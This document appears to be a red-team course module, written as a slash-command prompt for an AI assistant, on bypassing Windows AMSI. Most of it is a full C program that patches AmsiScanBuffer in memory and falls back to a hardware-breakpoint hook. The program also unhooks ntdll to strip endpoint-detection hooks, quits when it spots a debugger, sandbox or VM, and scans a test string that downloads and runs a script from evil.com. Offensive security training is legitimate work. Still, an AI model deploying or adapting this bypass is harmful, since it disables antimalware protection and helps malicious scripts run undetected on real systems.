---
argument-hint: "[question or task]"
---
# Week 7: Defeating Windows Security Boundaries: Day 2: AMSI Bypass and Script-Based Attack Techniques (windows)

> Use this only on systems you own or are explicitly authorised to test. If the scope or rules of engagement are unclear, ask before acting.

> Command: `/red:win:boundaries:amsi:windows [question or task]`. If no input follows, or it still reads as a placeholder, take the target from the conversation, or ask for it and its scope. Input: $ARGUMENTS

This is one section of the `red:win:boundaries` course. Run `/red:win:boundaries` for the list of its sections.

## Day 2: AMSI Bypass and Script-Based Attack Techniques

- **Goal**: Master AMSI internals and implement multiple bypass techniques for script-based attacks.
- **Activities**:
  - _Reading_:
    - [AMSI Documentation](https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal)
    - [AMSI How It Works](https://learn.microsoft.com/en-us/windows/win32/amsi/how-amsi-helps)
    - [RastaMouse - AMSI Bypass Analysis](https://rastamouse.me/memory-patching-amsi-bypass/)
  - _Online Resources_:
    - [Introduction to Sandbox Evasion and AMSI Bypasses](https://www.youtube.com/watch?v=F_BvtXzH4a4)
    - [Blind EDR with Windows Symbolic Link](https://www.zerosalarium.com/2025/01/byovd%20next%20level%20blind%20EDR%20windows%20symbolic%20link.html)
    - [S3cur3Th1sSh1t - AMSI Bypass Compilation](https://s3cur3th1ssh1t.github.io/Bypass_AMSI_by_manual_modification/)
    - [AMSITrigger Tool](https://github.com/RythmStick/AMSITrigger) - Find AMSI trigger strings

### Context: Why AMSI Matters for Red Teams

AMSI scans PowerShell, JavaScript, VBScript, and .NET assembly loads in real-time. Before AMSI, attackers could execute obfuscated malicious scripts that bypassed static file scanning. AMSI closed this gap - now we need to bypass it.

### Deliverables

- [ ] Understand AMSI architecture and scan flow
- [ ] Implement multiple AMSI bypass techniques
- [ ] Use AMSITrigger to identify detection triggers
- [ ] Build a custom AMSI bypass for your payload

### AMSI Architecture (Attack Perspective)

```text
┌─────────────────────────────────────────────────────────────────┐
│                    AMSI Scan Flow                               │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  PowerShell.exe (your payload)                                  │
│        │                                                        │
│        ▼                                                        │
│  ┌─────────────────┐                                            │
│  │ amsi.dll        │  <- Loaded into every script host process  │
│  │                 │                                            │
│  │ AmsiInitialize()│  <- Creates AMSI context                   │
│  │ AmsiScanBuffer()│  <- Scans script content <- PATCH TARGET   │
│  │ AmsiScanString()│  <- Scans strings                          │
│  └─────────────────┘                                            │
│        │                                                        │
│        ▼                                                        │
│  ┌──────────────┐                                               │
│  │ Windows      │                                               │
│  │ Defender     │  <- Receives scan request, returns verdict    │
│  └──────────────┘                                               │
│        │                                                        │
│        ▼                                                        │
│  AMSI_RESULT:                                                   │
│  - AMSI_RESULT_CLEAN (0)      -> Execute allowed                │
│  - AMSI_RESULT_DETECTED (32768) -> Block execution              │
│                                                                 │
│  BYPASS STRATEGIES:                                             │
│  1. Patch AmsiScanBuffer to return CLEAN                        │
│  2. Corrupt AMSI context (amsiContext)                          │
│  3. Unhook/unload amsi.dll                                      │
│  4. Obfuscate payload to avoid signatures                       │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

### 1. Multi-Stage Bypass

```c
// amsi_bypass_multi.c
// Compile: cl src\amsi_bypass_multi.c /Fe:bin\amsi_bypass_multi.exe /MT wininet.lib
// Usage: .\bin\amsi_bypass_multi.exe --no-checks (for VMs/testing)

#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>
#include <winternl.h>
#include <intrin.h>
#include <psapi.h>
#include <wininet.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "wininet.lib")

// AMSI definitions
typedef enum AMSI_RESULT {
    AMSI_RESULT_CLEAN = 0,
    AMSI_RESULT_NOT_DETECTED = 1,
    AMSI_RESULT_BLOCKED_BY_ADMIN_START = 16384,
    AMSI_RESULT_BLOCKED_BY_ADMIN_END = 20479,
    AMSI_RESULT_DETECTED = 32768
} AMSI_RESULT;

typedef void* HAMSICONTEXT;
typedef void* HAMSISESSION;

typedef struct _ANTI_ANALYSIS_CTX {
    BOOL is_debugged;
    BOOL is_sandbox;
    BOOL is_vm;
    DWORD time_delta;
} ANTI_ANALYSIS_CTX;

typedef struct _SYSCALL_ENTRY {
    DWORD syscall_number;
    PVOID function_address;
    WCHAR* function_name;
} SYSCALL_ENTRY;

typedef struct _HWBP_CTX {
    HANDLE thread_handle;
    CONTEXT ctx;
    DWORD64 original_amsi_addr;
    BYTE original_bytes[16];
} HWBP_CTX;

static ANTI_ANALYSIS_CTX g_anti_ctx = {0};
static HWBP_CTX g_hwbp_ctx = {0};
static BOOL g_bypass_active = FALSE;
static BOOL g_skip_anti_analysis = FALSE;  // Flag to skip anti-analysis checks

BOOL CheckDebuggerPresence() {
    BOOL is_remote_debugger = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &is_remote_debugger);

    PVOID peb = (PVOID)__readgsqword(0x60);
    DWORD nt_global_flag = *(DWORD*)((BYTE*)peb + 0xBC);
    BOOL is_debugged_nt = (nt_global_flag & 0x70) != 0;

    HANDLE heap = GetProcessHeap();
    DWORD heap_flags = *(DWORD*)((BYTE*)heap + 0x70);
    BOOL is_debugged_heap = (heap_flags & 2) != 0;

    return is_remote_debugger || is_debugged_nt || is_debugged_heap;
}

BOOL CheckSandboxEnvironment() {
    WCHAR system32[MAX_PATH];
    GetSystemDirectoryW(system32, MAX_PATH);

    WCHAR sandbox_files[][MAX_PATH] = {
        L"\\drivers\\vboxdrv.sys",
        L"\\drivers\\VBoxMouse.sys",
        L"\\drivers\\VBoxGuest.sys",
        L"\\drivers\\vmware.sys",
        L"\\drivers\\vmx86.sys"
    };

    for (int i = 0; i < 5; i++) {
        WCHAR full_path[MAX_PATH];
        wcscpy_s(full_path, MAX_PATH, system32);
        wcscat_s(full_path, MAX_PATH, sandbox_files[i]);

        if (GetFileAttributesW(full_path) != INVALID_FILE_ATTRIBUTES) {
            return TRUE;
        }
    }

    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return FALSE;

    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    if (Process32FirstW(snapshot, &pe32)) {
        do {
            WCHAR* sandbox_processes[] = {
                L"vboxservice.exe",
                L"vboxtray.exe",
                L"vmtoolsd.exe",
                L"vmwareuser.exe",
                L"procmon.exe",
                L"wireshark.exe"
            };

            for (int i = 0; i < 6; i++) {
                if (_wcsicmp(pe32.szExeFile, sandbox_processes[i]) == 0) {
                    CloseHandle(snapshot);
                    return TRUE;
                }
            }
        } while (Process32NextW(snapshot, &pe32));
    }

    CloseHandle(snapshot);
    return FALSE;
}

BOOL CheckVMEnvironment() {
    int cpuid_result[4];
    __cpuid(cpuid_result, 1);
    BOOL hypervisor_present = (cpuid_result[2] & 0x80000000) != 0;

    __cpuid(cpuid_result, 0x40000000);
    BOOL hypervisor_leaf = cpuid_result[0] >= 0x40000000;

    HKEY hKey;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services\\VBoxService", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        RegCloseKey(hKey);
        return TRUE;
    }

    return hypervisor_present || hypervisor_leaf;
}

BOOL GetWebServerTime(SYSTEMTIME* serverTime) {
    HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet) return FALSE;

    // Use a reliable time server
    HINTERNET hConnect = InternetOpenUrlA(hInternet, "http://www.google.com", NULL, 0,
                                          INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0);
    if (!hConnect) {
        InternetCloseHandle(hInternet);
        return FALSE;
    }

    // Get Date header from HTTP response
    char dateBuffer[128];
    DWORD bufferSize = sizeof(dateBuffer);
    DWORD index = 0;

    if (HttpQueryInfoA(hConnect, HTTP_QUERY_DATE, dateBuffer, &bufferSize, &index)) {
        // Parse HTTP date format: "Day, DD Mon YYYY HH:MM:SS GMT"
        // Example: "Wed, 21 Oct 2015 07:28:00 GMT"

        SYSTEMTIME st = {0};
        char monthStr[4] = {0};
        char dayStr[4] = {0};
        int day, year, hour, minute, second;

        // Parse into int first, then convert to WORD
        sscanf_s(dateBuffer, "%*3s, %d %3s %d %d:%d:%d",
                 &day, monthStr, 4, &year, &hour, &minute, &second);

        st.wDay = (WORD)day;
        st.wYear = (WORD)year;
        st.wHour = (WORD)hour;
        st.wMinute = (WORD)minute;
        st.wSecond = (WORD)second;

        // Convert month string to number
        const char* months[] = {"Jan", "Feb", "Mar", "Apr", "May", "Jun",
                               "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"};
        for (int i = 0; i < 12; i++) {
            if (strcmp(monthStr, months[i]) == 0) {
                st.wMonth = i + 1;
                break;
            }
        }

        *serverTime = st;
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hInternet);
        return TRUE;
    }

    InternetCloseHandle(hConnect);
    InternetCloseHandle(hInternet);
    return FALSE;
}

DWORD SystemTimeDiffMs(SYSTEMTIME* st1, SYSTEMTIME* st2) {
    FILETIME ft1, ft2;
    ULARGE_INTEGER uli1, uli2;

    SystemTimeToFileTime(st1, &ft1);
    SystemTimeToFileTime(st2, &ft2);

    uli1.LowPart = ft1.dwLowDateTime;
    uli1.HighPart = ft1.dwHighDateTime;
    uli2.LowPart = ft2.dwLowDateTime;
    uli2.HighPart = ft2.dwHighDateTime;

    ULONGLONG diff = (uli2.QuadPart - uli1.QuadPart) / 10000; // Convert to milliseconds
    return (DWORD)diff;
}

VOID InitializeAntiAnalysis() {
    if (g_skip_anti_analysis) {
        printf("[*] Anti-analysis checks SKIPPED (--no-checks flag)\n");
        return;
    }

    g_anti_ctx.is_debugged = CheckDebuggerPresence();
    g_anti_ctx.is_sandbox = CheckSandboxEnvironment();
    g_anti_ctx.is_vm = CheckVMEnvironment();

    printf("[*] Checking for time manipulation (fetching from web server)...\n");

    SYSTEMTIME webTime1, webTime2;
    BOOL useWebTime = GetWebServerTime(&webTime1);

    if (useWebTime) {
        printf("[+] Got initial web server time\n");
        Sleep(2000);  // Sleep for 2 seconds

        if (GetWebServerTime(&webTime2)) {
            g_anti_ctx.time_delta = SystemTimeDiffMs(&webTime1, &webTime2);
            printf("[+] Web server time delta: %dms (expected ~2000ms)\n", g_anti_ctx.time_delta);

            // If time delta is way off, sandbox is manipulating time
            if (g_anti_ctx.time_delta < 1500 || g_anti_ctx.time_delta > 3000) {
                printf("[!] Time manipulation detected (web server check)\n");
                g_anti_ctx.is_sandbox = TRUE;
            }
        } else {
            printf("[-] Failed to get second web time, falling back to local check\n");
            useWebTime = FALSE;
        }
    }

    if (!useWebTime) {
        printf("[*] Using local time check (less reliable)\n");
        DWORD start_time = GetTickCount();
        Sleep(100);
        DWORD end_time = GetTickCount();
        g_anti_ctx.time_delta = end_time - start_time;
        printf("[*] Local time delta: %dms (expected ~100ms)\n", g_anti_ctx.time_delta);
    }

    printf("\n[*] Anti-analysis results:\n");
    printf("    Debugger: %s\n", g_anti_ctx.is_debugged ? "DETECTED" : "Not detected");
    printf("    Sandbox: %s\n", g_anti_ctx.is_sandbox ? "DETECTED" : "Not detected");
    printf("    VM: %s\n", g_anti_ctx.is_vm ? "DETECTED" : "Not detected");
    printf("    Time check: %s\n", useWebTime ? "Web server (reliable)" : "Local (unreliable)");

    if (g_anti_ctx.is_debugged || g_anti_ctx.is_sandbox || g_anti_ctx.is_vm) {
        printf("[!] Analysis environment detected - exiting for safety\n");
        printf("[*] Use --no-checks flag to bypass this protection\n");
        ExitProcess(0);
    }
}

DWORD GetSyscallNumber(const WCHAR* function_name) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return 0;

    // Convert wide string to ANSI for GetProcAddress
    char function_name_ansi[256];
    WideCharToMultiByte(CP_ACP, 0, function_name, -1, function_name_ansi, sizeof(function_name_ansi), NULL, NULL);

    BYTE* function_addr = (BYTE*)GetProcAddress(ntdll, function_name_ansi);
    if (!function_addr) return 0;

    for (int i = 0; i < 20; i++) {
        if (function_addr[i] == 0x48 && function_addr[i+1] == 0xB8) {
            return *(DWORD*)&function_addr[i+2];
        }
    }

    return 0;
}

PVOID GetIndirectSyscallStub(const WCHAR* function_name) {
    PVOID stub = VirtualAlloc(NULL, 0x20, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!stub) return NULL;

    DWORD syscall_num = GetSyscallNumber(function_name);
    if (syscall_num == 0) {
        VirtualFree(stub, 0, MEM_RELEASE);
        return NULL;
    }

    BYTE* code = (BYTE*)stub;
    *code++ = 0x48; *code++ = 0xB8;  // mov rax, imm64
    *(DWORD*)code = syscall_num; code += 4;
    *code++ = 0x00; *code++ = 0x00; *code++ = 0x00; *code++ = 0x00;
    *code++ = 0x0F; *code++ = 0x05;  // syscall
    *code++ = 0xC3;  // ret

    return stub;
}

BOOL UnhookNtdll() {
    WCHAR ntdll_path[MAX_PATH];
    GetSystemDirectoryW(ntdll_path, MAX_PATH);
    wcscat_s(ntdll_path, MAX_PATH, L"\\ntdll.dll");

    HANDLE hFile = CreateFileW(ntdll_path, GENERIC_READ, FILE_SHARE_READ,
                              NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    DWORD file_size = GetFileSize(hFile, NULL);
    BYTE* file_data = HeapAlloc(GetProcessHeap(), 0, file_size);
    if (!file_data) {
        CloseHandle(hFile);
        return FALSE;
    }

    DWORD bytes_read;
    if (!ReadFile(hFile, file_data, file_size, &bytes_read, NULL)) {
        HeapFree(GetProcessHeap(), 0, file_data);
        CloseHandle(hFile);
        return FALSE;
    }
    CloseHandle(hFile);

    PIMAGE_DOS_HEADER dos_hdr = (PIMAGE_DOS_HEADER)file_data;
    PIMAGE_NT_HEADERS nt_hdr = (PIMAGE_NT_HEADERS)(file_data + dos_hdr->e_lfanew);

    HMODULE ntdll_base = GetModuleHandleW(L"ntdll.dll");

    PIMAGE_SECTION_HEADER sections = (PIMAGE_SECTION_HEADER)(nt_hdr + 1);
    for (int i = 0; i < nt_hdr->FileHeader.NumberOfSections; i++) {
        if (strcmp((char*)sections[i].Name, ".text") == 0) {
            BYTE* loaded_text = (BYTE*)ntdll_base + sections[i].VirtualAddress;
            BYTE* disk_text = file_data + sections[i].PointerToRawData;

            DWORD old_protect;
            VirtualProtect(loaded_text, sections[i].SizeOfRawData,
                          PAGE_EXECUTE_READWRITE, &old_protect);

            memcpy(loaded_text, disk_text, sections[i].SizeOfRawData);

            VirtualProtect(loaded_text, sections[i].SizeOfRawData,
                          old_protect, &old_protect);
            break;
        }
    }

    HeapFree(GetProcessHeap(), 0, file_data);
    return TRUE;
}

BOOL UnhookNtdllFromKnownDlls() {
    printf("[*] Attempting KnownDlls unhooking method...\n");

    HANDLE hSection = NULL;
    PVOID pCleanNtdll = NULL;
    SIZE_T viewSize = 0;

    // NT API function pointers
    typedef NTSTATUS (NTAPI *NtOpenSection_t)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES);
    typedef NTSTATUS (NTAPI *NtMapViewOfSection_t)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T,
                                                    PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);
    typedef NTSTATUS (NTAPI *NtUnmapViewOfSection_t)(HANDLE, PVOID);
    typedef VOID (NTAPI *RtlInitUnicodeString_t)(PUNICODE_STRING, PCWSTR);

    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return FALSE;

    NtOpenSection_t pNtOpenSection = (NtOpenSection_t)GetProcAddress(ntdll, "NtOpenSection");
    NtMapViewOfSection_t pNtMapViewOfSection = (NtMapViewOfSection_t)GetProcAddress(ntdll, "NtMapViewOfSection");
    NtUnmapViewOfSection_t pNtUnmapViewOfSection = (NtUnmapViewOfSection_t)GetProcAddress(ntdll, "NtUnmapViewOfSection");
    RtlInitUnicodeString_t pRtlInitUnicodeString = (RtlInitUnicodeString_t)GetProcAddress(ntdll, "RtlInitUnicodeString");

    if (!pNtOpenSection || !pNtMapViewOfSection || !pNtUnmapViewOfSection || !pRtlInitUnicodeString) {
        printf("[-] Failed to get NT API functions\n");
        return FALSE;
    }

    // Open the KnownDlls section object
    UNICODE_STRING sectionName;
    pRtlInitUnicodeString(&sectionName, L"\\KnownDlls\\ntdll.dll");

    OBJECT_ATTRIBUTES objAttr;
    InitializeObjectAttributes(&objAttr, &sectionName, OBJ_CASE_INSENSITIVE, NULL, NULL);

    NTSTATUS status = pNtOpenSection(&hSection, SECTION_MAP_READ, &objAttr);
    if (status != 0) {
        printf("[-] NtOpenSection failed: 0x%X\n", status);
        return FALSE;
    }

    printf("[+] Opened KnownDlls\\ntdll.dll section\n");

    // Map the clean ntdll into our process
    status = pNtMapViewOfSection(hSection, GetCurrentProcess(), &pCleanNtdll,
                                 0, 0, NULL, &viewSize, 1, 0, PAGE_READONLY);

    if (status != 0) {
        printf("[-] NtMapViewOfSection failed: 0x%X\n", status);
        CloseHandle(hSection);
        return FALSE;
    }

    printf("[+] Mapped clean ntdll at: 0x%p\n", pCleanNtdll);

    // Copy .text section from clean ntdll to hooked ntdll
    HMODULE hookedNtdll = GetModuleHandleW(L"ntdll.dll");

    PIMAGE_DOS_HEADER dosHdr = (PIMAGE_DOS_HEADER)pCleanNtdll;
    PIMAGE_NT_HEADERS ntHdr = (PIMAGE_NT_HEADERS)((BYTE*)pCleanNtdll + dosHdr->e_lfanew);

    PIMAGE_SECTION_HEADER sections = IMAGE_FIRST_SECTION(ntHdr);
    for (int i = 0; i < ntHdr->FileHeader.NumberOfSections; i++) {
        if (strcmp((char*)sections[i].Name, ".text") == 0) {
            DWORD oldProtect;
            BYTE* dest = (BYTE*)hookedNtdll + sections[i].VirtualAddress;
            BYTE* src = (BYTE*)pCleanNtdll + sections[i].VirtualAddress;

            VirtualProtect(dest, sections[i].Misc.VirtualSize, PAGE_EXECUTE_READWRITE, &oldProtect);
            memcpy(dest, src, sections[i].Misc.VirtualSize);
            VirtualProtect(dest, sections[i].Misc.VirtualSize, oldProtect, &oldProtect);

            printf("[+] Restored .text section (%d bytes)\n", sections[i].Misc.VirtualSize);
            break;
        }
    }

    pNtUnmapViewOfSection(GetCurrentProcess(), pCleanNtdll);
    CloseHandle(hSection);

    printf("[+] KnownDlls unhooking complete\n");
    return TRUE;
}

BOOL UnhookNtdllFromSuspendedProcess() {
    printf("[*] Attempting suspended process unhooking method...\n");

    // Create a suspended process (any legitimate Windows binary)
    STARTUPINFOA si = {sizeof(si)};
    PROCESS_INFORMATION pi;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    if (!CreateProcessA("C:\\Windows\\System32\\cmd.exe", NULL, NULL, NULL,
                       FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        printf("[-] Failed to create suspended process: %d\n", GetLastError());
        return FALSE;
    }

    printf("[+] Created suspended process (PID: %d)\n", pi.dwProcessId);

    // Get ntdll base address in our process
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtdll) {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }

    // Read the clean ntdll from suspended process memory
    PIMAGE_DOS_HEADER dosHdr = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS ntHdr = (PIMAGE_NT_HEADERS)((BYTE*)hNtdll + dosHdr->e_lfanew);

    PIMAGE_SECTION_HEADER sections = IMAGE_FIRST_SECTION(ntHdr);
    BOOL success = FALSE;

    for (int i = 0; i < ntHdr->FileHeader.NumberOfSections; i++) {
        if (strcmp((char*)sections[i].Name, ".text") == 0) {
            BYTE* cleanText = (BYTE*)malloc(sections[i].Misc.VirtualSize);
            if (!cleanText) break;

            SIZE_T bytesRead;

            // Read clean .text section from suspended process
            BYTE* remoteAddr = (BYTE*)hNtdll + sections[i].VirtualAddress;
            if (ReadProcessMemory(pi.hProcess, remoteAddr, cleanText,
                                 sections[i].Misc.VirtualSize, &bytesRead)) {

                printf("[+] Read %zu bytes from suspended process\n", bytesRead);

                // Write to our hooked ntdll
                DWORD oldProtect;
                BYTE* localAddr = (BYTE*)hNtdll + sections[i].VirtualAddress;
                VirtualProtect(localAddr, sections[i].Misc.VirtualSize,
                             PAGE_EXECUTE_READWRITE, &oldProtect);
                memcpy(localAddr, cleanText, sections[i].Misc.VirtualSize);
                VirtualProtect(localAddr, sections[i].Misc.VirtualSize,
                             oldProtect, &oldProtect);

                printf("[+] Restored .text section from clean copy\n");
                success = TRUE;
            } else {
                printf("[-] ReadProcessMemory failed: %d\n", GetLastError());
            }

            free(cleanText);
            break;
        }
    }

    // Clean up - terminate the suspended process
    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    if (success) {
        printf("[+] Suspended process unhooking complete\n");
    }

    return success;
}

LONG CALLBACK HardwareBypassHandler(EXCEPTION_POINTERS* ExceptionInfo) {
    if (ExceptionInfo->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        if (ExceptionInfo->ExceptionRecord->ExceptionAddress == (PVOID)g_hwbp_ctx.original_amsi_addr) {
            ExceptionInfo->ContextRecord->Rax = 0x80070057;  // E_INVALIDARG
            ExceptionInfo->ContextRecord->Rip += 3;  // Skip original instruction

            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

BOOL SetHardwareBreakpointBypass() {
    HMODULE amsi = LoadLibraryW(L"amsi.dll");
    if (!amsi) {
        printf("[-] Failed to load amsi.dll\n");
        return FALSE;
    }

    PVOID amsi_scan = GetProcAddress(amsi, "AmsiScanBuffer");
    if (!amsi_scan) {
        printf("[-] Failed to get AmsiScanBuffer address\n");
        return FALSE;
    }

    printf("[*] AmsiScanBuffer address: 0x%p\n", amsi_scan);

    g_hwbp_ctx.original_amsi_addr = (DWORD64)amsi_scan;

    g_hwbp_ctx.thread_handle = GetCurrentThread();
    g_hwbp_ctx.ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    if (!GetThreadContext(g_hwbp_ctx.thread_handle, &g_hwbp_ctx.ctx)) {
        printf("[-] GetThreadContext failed: %d\n", GetLastError());
        return FALSE;
    }

    g_hwbp_ctx.ctx.Dr0 = (DWORD64)amsi_scan;
    g_hwbp_ctx.ctx.Dr7 = (1 << 0) | (3 << 16);  // Enable DR0, execute breakpoint

    if (!SetThreadContext(g_hwbp_ctx.thread_handle, &g_hwbp_ctx.ctx)) {
        printf("[-] SetThreadContext failed: %d\n", GetLastError());
        return FALSE;
    }

    if (!AddVectoredExceptionHandler(1, HardwareBypassHandler)) {
        printf("[-] AddVectoredExceptionHandler failed\n");
        return FALSE;
    }

    printf("[+] Hardware breakpoint set at 0x%p\n", amsi_scan);
    return TRUE;
}

BOOL BypassAmsiAdvanced() {
    printf("[*] Initializing anti-analysis checks...\n");
    InitializeAntiAnalysis();

    printf("[*] Unhooking ntdll to remove EDR hooks...\n");

    BOOL unhook_success = FALSE;

    // Method 1: Suspended process
    if (UnhookNtdllFromSuspendedProcess()) {
        unhook_success = TRUE;
        printf("[+] Used suspended process method\n");
    }
    // Method 2: KnownDlls
    else if (UnhookNtdllFromKnownDlls()) {
        unhook_success = TRUE;
        printf("[+] Used KnownDlls method\n");
    }
    // Method 3: Disk read
    else if (UnhookNtdll()) {
        unhook_success = TRUE;
        printf("[+] Used disk read method (fallback)\n");
    }

    if (!unhook_success) {
        printf("[-] All unhooking methods failed\n");
        return FALSE;
    }

    printf("[+] Ntdll unhooking complete\n");

    // Get AMSI function address
    HMODULE amsi = LoadLibraryW(L"amsi.dll");
    if (!amsi) {
        printf("[-] Failed to load amsi.dll\n");
        return FALSE;
    }

    PVOID amsi_scan = GetProcAddress(amsi, "AmsiScanBuffer");
    if (!amsi_scan) {
        printf("[-] Failed to get AmsiScanBuffer\n");
        return FALSE;
    }

    printf("[*] AmsiScanBuffer at: 0x%p\n", amsi_scan);

    // Try direct memory patch first (more reliable on modern Windows)
    printf("[*] Attempting direct memory patch...\n");
    DWORD old_protect;
    if (VirtualProtect(amsi_scan, 16, PAGE_EXECUTE_READWRITE, &old_protect)) {
        // Save original bytes
        memcpy(g_hwbp_ctx.original_bytes, amsi_scan, 16);

        // Patch: mov eax, 0x80070057; ret (E_INVALIDARG)
        BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
        memcpy(amsi_scan, patch, sizeof(patch));

        VirtualProtect(amsi_scan, 16, old_protect, &old_protect);
        printf("[+] Memory patch applied successfully\n");

        g_bypass_active = TRUE;
        printf("[+] AMSI bypass activated successfully\n");
        return TRUE;
    } else {
        printf("[-] VirtualProtect failed: %d\n", GetLastError());
        printf("[*] Trying hardware breakpoint method as fallback...\n");

        // Fallback to hardware breakpoint (less reliable on modern Windows)
        if (SetHardwareBreakpointBypass()) {
            g_bypass_active = TRUE;
            printf("[+] AMSI bypass activated successfully (hardware breakpoint)\n");
            return TRUE;
        } else {
            printf("[-] All AMSI bypass methods failed\n");
            return FALSE;
        }
    }
}

VOID TestAmsiBypass() {
    printf("[*] Testing AMSI bypass with actual AMSI scan...\n");

    // Load amsi.dll and get function pointers
    HMODULE hAmsi = LoadLibraryW(L"amsi.dll");
    if (!hAmsi) {
        printf("[-] Failed to load amsi.dll\n");
        return;
    }

    // Function prototypes
    typedef HRESULT (WINAPI* AmsiInitialize_t)(LPCWSTR appName, HAMSICONTEXT* amsiContext);
    typedef HRESULT (WINAPI* AmsiScanBuffer_t)(HAMSICONTEXT amsiContext, PVOID buffer, ULONG length, LPCWSTR contentName, HAMSISESSION amsiSession, AMSI_RESULT* result);
    typedef void (WINAPI* AmsiUninitialize_t)(HAMSICONTEXT amsiContext);

    AmsiInitialize_t pAmsiInitialize = (AmsiInitialize_t)GetProcAddress(hAmsi, "AmsiInitialize");
    AmsiScanBuffer_t pAmsiScanBuffer = (AmsiScanBuffer_t)GetProcAddress(hAmsi, "AmsiScanBuffer");
    AmsiUninitialize_t pAmsiUninitialize = (AmsiUninitialize_t)GetProcAddress(hAmsi, "AmsiUninitialize");

    if (!pAmsiInitialize || !pAmsiScanBuffer || !pAmsiUninitialize) {
        printf("[-] Failed to get AMSI function pointers\n");
        return;
    }

    // Initialize AMSI
    HAMSICONTEXT amsiContext = NULL;
    HRESULT hr = pAmsiInitialize(L"AMSIBypassTest", &amsiContext);
    if (FAILED(hr)) {
        printf("[-] AmsiInitialize failed: 0x%08X\n", hr);
        return;
    }

    // Test with known malicious string (EICAR-like for AMSI)
    const char* malicious_script = "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')";

    printf("[*] Scanning malicious PowerShell command...\n");
    printf("    Test string: %s\n", malicious_script);

    AMSI_RESULT scanResult = AMSI_RESULT_CLEAN;
    hr = pAmsiScanBuffer(amsiContext, (PVOID)malicious_script, (ULONG)strlen(malicious_script),
                         L"PowerShellScript", NULL, &scanResult);

    printf("\n[*] AMSI Scan Results:\n");
    printf("    HRESULT: 0x%08X ", hr);

    BOOL bypass_working = FALSE;

    if (hr == 0x80070057) {  // E_INVALIDARG - our bypass return value
        printf("(E_INVALIDARG - BYPASS SUCCESSFUL!)\n");
        printf("    [+] AMSI returned E_INVALIDARG - bypass is working!\n");
        printf("    [+] Malicious content would NOT be blocked\n");
        bypass_working = TRUE;
    } else if (SUCCEEDED(hr)) {
        printf("(Success)\n");
        printf("    Scan Result: ");
        switch (scanResult) {
            case AMSI_RESULT_CLEAN:
                printf("CLEAN (0) - Bypass may be working\n");
                bypass_working = TRUE;
                break;
            case AMSI_RESULT_NOT_DETECTED:
                printf("NOT_DETECTED (1) - Bypass may be working\n");
                bypass_working = TRUE;
                break;
            case AMSI_RESULT_BLOCKED_BY_ADMIN_START:
            case AMSI_RESULT_BLOCKED_BY_ADMIN_END:
                printf("BLOCKED_BY_ADMIN (%d) - Admin policy blocking\n", scanResult);
                break;
            case AMSI_RESULT_DETECTED:
                printf("DETECTED (32768) - BYPASS FAILED!\n");
                printf("    [!] AMSI is still active and detecting malicious content\n");
                break;
            default:
                printf("%d\n", scanResult);
        }
    } else {
        printf("(Failed)\n");
        printf("    [!] AMSI scan failed with error\n");
    }

    // Test with AMSI test sample (guaranteed to trigger detection if AMSI is active)
    const char* amsi_test_sample = "AMSI Test Sample: 7e72c3ce-861b-4339-8740-0ac1484c1386";
    printf("\n[*] Scanning AMSI test sample (should always detect if AMSI active)...\n");

    scanResult = AMSI_RESULT_CLEAN;
    hr = pAmsiScanBuffer(amsiContext, (PVOID)amsi_test_sample, (ULONG)strlen(amsi_test_sample),
                         L"AMSITestSample", NULL, &scanResult);

    printf("    HRESULT: 0x%08X ", hr);
    if (hr == 0x80070057) {
        printf("(E_INVALIDARG - BYPASS CONFIRMED!)\n");
        printf("    [+] Even AMSI test sample bypassed - bypass is definitely working!\n");
        g_bypass_active = TRUE;
    } else if (SUCCEEDED(hr)) {
        printf("(Success)\n");
        if (scanResult >= AMSI_RESULT_DETECTED) {
            printf("    Result: DETECTED - BYPASS FAILED!\n");
            printf("    [!] AMSI is still active\n");
            g_bypass_active = FALSE;
        } else {
            printf("    Result: %d - Bypass may be working\n", scanResult);
            if (bypass_working) {
                g_bypass_active = TRUE;
            }
        }
    } else {
        printf("    HRESULT indicates failure\n");
        g_bypass_active = FALSE;
    }

    pAmsiUninitialize(amsiContext);
    printf("\n");
}

